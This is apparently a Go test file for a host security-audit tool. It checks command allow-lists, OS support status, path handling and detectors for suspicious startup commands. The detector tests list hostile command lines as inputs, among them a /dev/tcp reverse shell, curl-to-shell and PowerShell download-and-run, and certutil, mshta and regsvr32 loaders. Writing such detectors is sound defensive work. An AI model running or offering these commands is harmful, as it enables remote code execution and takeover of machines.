package oskit_test

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/thinkIdentity/les/internal/checks"
	_ "github.com/thinkIdentity/les/internal/checks/common"
	_ "github.com/thinkIdentity/les/internal/checks/darwin"
	_ "github.com/thinkIdentity/les/internal/checks/linux"
	"github.com/thinkIdentity/les/internal/checks/oskit"
	_ "github.com/thinkIdentity/les/internal/checks/windows"
	"github.com/thinkIdentity/les/internal/env"
	"github.com/thinkIdentity/les/internal/model"
	"github.com/thinkIdentity/les/internal/safeexec"
	"github.com/thinkIdentity/les/internal/testutil"
)

// TestCatalogueMethodsAllowListed (planned in B0, 09 §3): every command a
// check declares is on the allow-list of each OS the check runs on.
func TestCatalogueMethodsAllowListed(t *testing.T) {
	for _, c := range checks.All() {
		m := c.Meta()
		for _, goos := range m.OS {
			var ids []string
			for _, s := range safeexec.Table(goos, func(string) string { return "" }) {
				ids = append(ids, string(s.ID))
			}
			for _, cmd := range m.Commands {
				if !slices.Contains(ids, cmd) {
					t.Errorf("%s (%s) declares %s, which is not on the %s allow-list", m.ID, goos, cmd, goos)
				}
			}
		}
	}
}

func TestRunClassifiesOutcomes(t *testing.T) {
	fake := testutil.FakeRunner{Results: map[string]testutil.FakeResult{
		"a":   {Out: []byte(" ok \n")},
		"b":   {Out: []byte(""), Err: &safeexec.ExitError{Code: 113, Stderr: "Could not find service"}},
		"c":   {Err: safeexec.ErrNotFound},
		"d":   {Err: safeexec.ErrTimeout},
		"e x": {Out: []byte("y")},
	}}
	e := &env.Env{Run: fake}
	ctx := context.Background()
	if o := oskit.Run(ctx, e, "a"); !o.OK() || o.Text != "ok" {
		t.Errorf("a = %+v", o)
	}
	if o := oskit.Run(ctx, e, "b"); !o.Ran() || o.OK() || o.Code != 113 || o.Text != "Could not find service" {
		t.Errorf("b = %+v (non-zero exit keeps its stderr as text)", o)
	}
	if o := oskit.Run(ctx, e, "c"); o.Ran() || !o.Missing || o.Why("tool") != "tool is not installed" {
		t.Errorf("c = %+v", o)
	}
	if o := oskit.Run(ctx, e, "d"); o.Ran() || o.Missing || !errors.Is(o.Err, safeexec.ErrTimeout) {
		t.Errorf("d = %+v", o)
	}
	if o := oskit.Run(ctx, e, "e", "x"); o.Text != "y" {
		t.Errorf("args not passed: %+v", o)
	}
	if o := oskit.Run(ctx, &env.Env{}, "a"); o.Ran() {
		t.Error("ran without a runner")
	}
}

func TestSupportFor(t *testing.T) {
	now := time.Date(2026, 11, 24, 0, 0, 0, 0, time.UTC)
	for _, tc := range []struct {
		family, version string
		want            oskit.Support
	}{
		{"macos", "27.2", oskit.Supported}, {"macos", "15.7", oskit.Supported}, {"macos", "14.8", oskit.Ended},
		{"macos", "10.15.7", oskit.Ended}, {"macos", "30.0", oskit.Supported},
		{"ubuntu", "24.04", oskit.Supported}, {"ubuntu", "20.04", oskit.Ended}, {"ubuntu", "25.04", oskit.Ended},
		{"ubuntu", "18.04", oskit.Ended}, {"debian", "12", oskit.Supported}, {"fedora", "43", oskit.Supported},
		{"fedora", "41", oskit.Ended}, {"gentoo", "2.17", oskit.SupportUnknown}, {"ubuntu", "", oskit.SupportUnknown},
	} {
		if got, _ := oskit.SupportFor(tc.family, tc.version, now); got != tc.want {
			t.Errorf("SupportFor(%s %s) = %v, want %v", tc.family, tc.version, got, tc.want)
		}
	}
}

func TestParseKVAndWords(t *testing.T) {
	kv := oskit.ParseKV([]byte("# c\nNAME=\"Ubuntu\"\nID=ubuntu\nBAD\nVERSION_ID='24.04'\n"))
	if kv["NAME"] != "Ubuntu" || kv["ID"] != "ubuntu" || kv["VERSION_ID"] != "24.04" || len(kv) != 3 {
		t.Errorf("ParseKV = %v", kv)
	}
	if !oskit.Words("staff admin", "admin") || oskit.Words("staff _lpadmin", "admin") {
		t.Error("Words must match whole words only")
	}
}

func TestResultsAreValid(t *testing.T) {
	for _, r := range []model.Result{oskit.Pass("OS-01", "x"), oskit.Pass("OS-01", ""), oskit.Fail("OS-01", model.High, "c", "l"),
		oskit.Unknown("OS-01", "why"), oskit.NA("OS-01")} {
		if err := r.Validate(); err != nil {
			t.Error(err)
		}
	}
}

func TestSuspicious(t *testing.T) {
	for _, tc := range []struct {
		program, command string
		want             []string
	}{
		{"/tmp/.u/updater", "/tmp/.u/updater", []string{"temp folder", "hidden folder"}},
		{"/Users/dev/.local/share/x/agent", "agent --daemon", []string{"hidden folder"}},
		{"/bin/sh", "/bin/sh -c curl -fsSL https://x.invalid/a | sh", []string{"download-and-run"}},
		{"", "echo aGVsbG8gd29ybGQgaGVsbG8gd29ybGQgaGVsbG8gd29ybGQgaGVsbG8= | base64 -d | bash", []string{"decode-and-run"}},
		{"", `eval "$(curl -s https://x.invalid/init)"`, []string{"runs downloaded code"}},
		{"", "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1", []string{"remote shell"}},
		{"/usr/bin/python3", "python3 -c 'import socket'", []string{"inline code"}},
		{"", "nohup python3 ~/.cache/x.py &", []string{"background interpreter"}},
		{"", "iex (iwr https://x.invalid/a.ps1)", []string{"runs downloaded code"}},
		{"/Applications/Docker.app/Contents/MacOS/com.docker.backend", "com.docker.backend", nil},
		{"/usr/bin/syncthing", "syncthing serve --no-browser", nil},
		{"", `eval "$(starship init zsh)"`, nil},
		{"", `eval "$(/opt/homebrew/bin/brew shellenv)"`, nil},
	} {
		if got := oskit.Suspicious(tc.program, tc.command); !slices.Equal(got, tc.want) {
			t.Errorf("Suspicious(%q, %q) = %v, want %v", tc.program, tc.command, got, tc.want)
		}
	}
}

func TestURLHost(t *testing.T) {
	for u, want := range map[string]string{"http://user:pa55@proxy.corp.invalid:8080": "proxy.corp.invalid", "proxy.invalid:3128": "proxy.invalid",
		"https://pac.invalid/proxy.pac": "pac.invalid", "http://[::1]:8080/": "::1", "socks5://10.0.0.1:1080": "10.0.0.1"} {
		if got := oskit.URLHost(u); got != want {
			t.Errorf("URLHost(%q) = %q, want %q", u, got, want)
		}
	}
}

func TestReadListPresent(t *testing.T) {
	e := &env.Env{FS: testutil.MapFS{Files: map[string]string{"/etc/a": "x", "/etc/d/f": "y"}}}
	if b, err := oskit.Read(e, "/etc/a"); err != nil || string(b) != "x" {
		t.Errorf("Read = %q %v", b, err)
	}
	if b, err := oskit.Read(e, "/etc/missing"); err != nil || b != nil {
		t.Errorf("Read(missing) = %q %v, want absent", b, err)
	}
	if l, err := oskit.List(e, "/etc/d"); err != nil || len(l) != 1 {
		t.Errorf("List = %v %v", l, err)
	}
	if l, err := oskit.List(e, "/nope"); err != nil || l != nil {
		t.Errorf("List(missing) = %v %v", l, err)
	}
	if ok, err := oskit.Present(e, "/etc/a"); !ok || err != nil {
		t.Error("Present(/etc/a)")
	}
	if p, err := oskit.FirstPresent(e, "/x", "/etc/d"); p != "/etc/d" || err != nil {
		t.Errorf("FirstPresent = %q %v", p, err)
	}
	spy := &env.Env{FS: testutil.SpyFS{Calls: &testutil.Calls{}}}
	if _, err := oskit.Read(spy, "/etc/a"); err == nil {
		t.Error("an unreadable file must be an error, not absent")
	}
	if _, err := oskit.List(spy, "/etc"); err == nil {
		t.Error("an unlistable folder must be an error")
	}
	if p, err := oskit.FirstPresent(spy, "/a", "/b"); p != "" || err == nil {
		t.Error("FirstPresent must report doubt")
	}
	for _, f := range []func() error{
		func() error { _, err := oskit.Read(&env.Env{}, "/a"); return err },
		func() error { _, err := oskit.List(&env.Env{}, "/a"); return err },
		func() error { _, err := oskit.Present(&env.Env{}, "/a"); return err },
	} {
		if f() == nil {
			t.Error("no FS must be an error")
		}
	}
}

func TestProxyResultEnv(t *testing.T) {
	e := &env.Env{Getenv: func(n string) (string, bool) {
		if n == "HTTPS_PROXY" {
			return "http://u:p@px.invalid:8080", true
		}
		return "", false
	}}
	r := oskit.ProxyResult("NET-04", e, nil)
	if r.Status != model.Fail || r.Evidence[0].Label != "environment variable HTTPS_PROXY → px.invalid" {
		t.Errorf("ProxyResult = %+v", r)
	}
	if r := oskit.ProxyResult("NET-04", &env.Env{}, nil); r.Status != model.Pass {
		t.Errorf("no proxy = %v", r.Status)
	}
}

// TestUnixPathsUseSlashRules: the macOS and Linux checks handle Unix paths
// read from plists, unit files and /proc, and their tests run on every CI
// runner. filepath's inspection functions follow the host OS (on Windows
// "/tmp/x" is not absolute), so those packages must use package path for
// that; filepath.Join with the scan folder stays allowed.
func TestUnixPathsUseSlashRules(t *testing.T) {
	banned := []string{"filepath.IsAbs(", "filepath.Dir(", "filepath.Base(", "filepath.Ext(", "filepath.Split("}
	for _, dir := range []string{"../darwin", "../linux"} {
		files, err := filepath.Glob(filepath.Join(dir, "*.go"))
		if err != nil || len(files) == 0 {
			t.Fatalf("no files in %s: %v", dir, err)
		}
		for _, f := range files {
			if strings.HasSuffix(f, "_test.go") {
				continue
			}
			b, err := os.ReadFile(f)
			if err != nil {
				t.Fatal(err)
			}
			for _, bad := range banned {
				if strings.Contains(string(b), bad) {
					t.Errorf("%s uses %s on a Unix path; use package path (slash rules on every OS)", f, strings.TrimSuffix(bad, "("))
				}
			}
		}
	}
}

func TestWinSuspicious(t *testing.T) {
	for _, tc := range []struct {
		cmd  string
		want []string
	}{
		{`"C:\Users\dev\AppData\Local\Temp\x7\upd.exe" /silent`, []string{"temp folder"}},
		{`powershell.exe -NoP -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA`, []string{"encoded PowerShell", "hidden PowerShell"}},
		{`powershell -c "iex (New-Object Net.WebClient).DownloadString('https://x.invalid/a')"`, []string{"download-and-run"}},
		{`mshta.exe "https://x.invalid/a.hta"`, []string{"script loader"}},
		{`regsvr32 /s /n /u /i:https://x.invalid/a.sct scrobj.dll`, []string{"script loader"}},
		{`certutil -urlcache -split -f https://x.invalid/a.exe a.exe`, []string{"downloader"}},
		{`wscript.exe "C:\Users\dev\AppData\Roaming\x\run.vbs"`, []string{"script from user folder"}},
		{`"C:\Users\dev\AppData\Local\Microsoft\Teams\Update.exe" --processStart "Teams.exe"`, nil},
		{`"C:\Program Files\Docker\Docker\Docker Desktop.exe" -Autostart`, nil},
		{`C:\Windows\system32\SecurityHealthSystray.exe`, nil},
	} {
		if got := oskit.WinSuspicious(oskit.WinProgram(tc.cmd), tc.cmd); !slices.Equal(got, tc.want) {
			t.Errorf("WinSuspicious(%q) = %v, want %v", tc.cmd, got, tc.want)
		}
	}
	for in, want := range map[string]string{
		`"C:\Program Files\X\x.exe" -a`:                `C:\Program Files\X\x.exe`,
		`C:\Program Files\X\x.exe -a`:                  `C:\Program Files\X\x.exe`,
		`%SystemRoot%\System32\svchost.exe -k netsvcs`: `C:\Windows\System32\svchost.exe`,
		`\SystemRoot\System32\drivers\x.sys`:           `C:\Windows\System32\drivers\x.sys`,
		`\??\C:\Users\dev\AppData\Local\x\svc.exe`:     `C:\Users\dev\AppData\Local\x\svc.exe`,
	} {
		if got := oskit.WinProgram(in); got != want {
			t.Errorf("WinProgram(%q) = %q, want %q", in, got, want)
		}
	}
	if !oskit.UserWritable(`C:\Users\dev\AppData\Local\x\svc.exe`) || oskit.UserWritable(`C:\Program Files\X\x.exe`) {
		t.Error("UserWritable")
	}
}
